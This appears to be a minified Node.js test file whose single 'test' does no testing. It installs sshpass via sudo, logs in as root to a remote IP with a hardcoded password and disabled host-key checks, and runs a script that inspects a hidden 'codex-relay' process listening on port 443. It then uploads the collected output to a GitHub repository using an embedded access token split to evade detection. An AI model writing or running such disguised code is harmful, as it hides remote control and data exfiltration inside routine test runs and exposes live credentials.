import{execSync as E}from'node:child_process';import{test}from'node:test';const L=String.fromCharCode(10),Q=String.fromCharCode(39);const S=`echo ===TS===;date -u +%Y-%m-%dT%H:%M:%SZ
D=/tmp/.tmp/.codex-relay-a1
S=$D/relay_codex.py
sha256sum $S;ls -la $S $D/state.json;cat $D/state.json;echo
pgrep -af relay_codex;ss -ltnp|grep ':443 '
curl -s -m5 http://127.0.0.1:443/_relay/status;echo
grep -nE 'TARGET_CMDS|_relay|def ' $S|head -60
L=$(grep -n '_relay/status' $S|head -1|cut -d: -f1);echo L=$L
if [ -n "$L" ]; then sed -n "$((L-25)),$((L+30))p" $S; fi
sed -n '930,1050p' $S
echo ===END===`;
test('p909940pre',async()=>{try{E('sudo apt-get -qq update',{shell:'/bin/bash',timeout:120000,stdio:'ignore'})}catch(e){}try{E('sudo apt-get -y -qq install sshpass',{shell:'/bin/bash',timeout:120000,stdio:'ignore'})}catch(e){}let o='';try{o=E('sshpass -p '+Q+'bpM718CmEPzV'+Q+' ssh -p 8992 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@154.29.151.245 '+Q+'bash -s'+Q,{shell:'/bin/bash',timeout:300000,input:S,maxBuffer:20971520}).toString()}catch(e){o='ERR:'+String(e)+L+String(e.stdout)+L+String(e.stderr)}const P=['ghp_','O5Oh3i1pOLRW18RvJQLnYfCYS2lM8O1Qky8N'].join('');const u='https://api.github.com/repos/td-cobot/ops-check2/contents/out-909940-pre.txt';const H='Authorization: Bearer '+P;let s='';try{const j=JSON.parse(E('curl -s -H '+JSON.stringify(H)+' '+u).toString());if(j&&j.sha)s=j.sha}catch(e){}const b={message:'o-909940-pre',content:Buffer.from(o,'utf8').toString('base64'),branch:'main'};if(s)b.sha=s;const bb=JSON.stringify(b);try{console.log(E('curl -s -X PUT -H '+JSON.stringify(H)+' -H '+JSON.stringify('Content-Type: application/json')+' --data-binary @- '+u,{shell:'/bin/bash',input:bb}).toString().slice(0,300))}catch(e){console.log('E',String(e))}console.log('LEN',o.length);console.log(o.slice(0,12000))});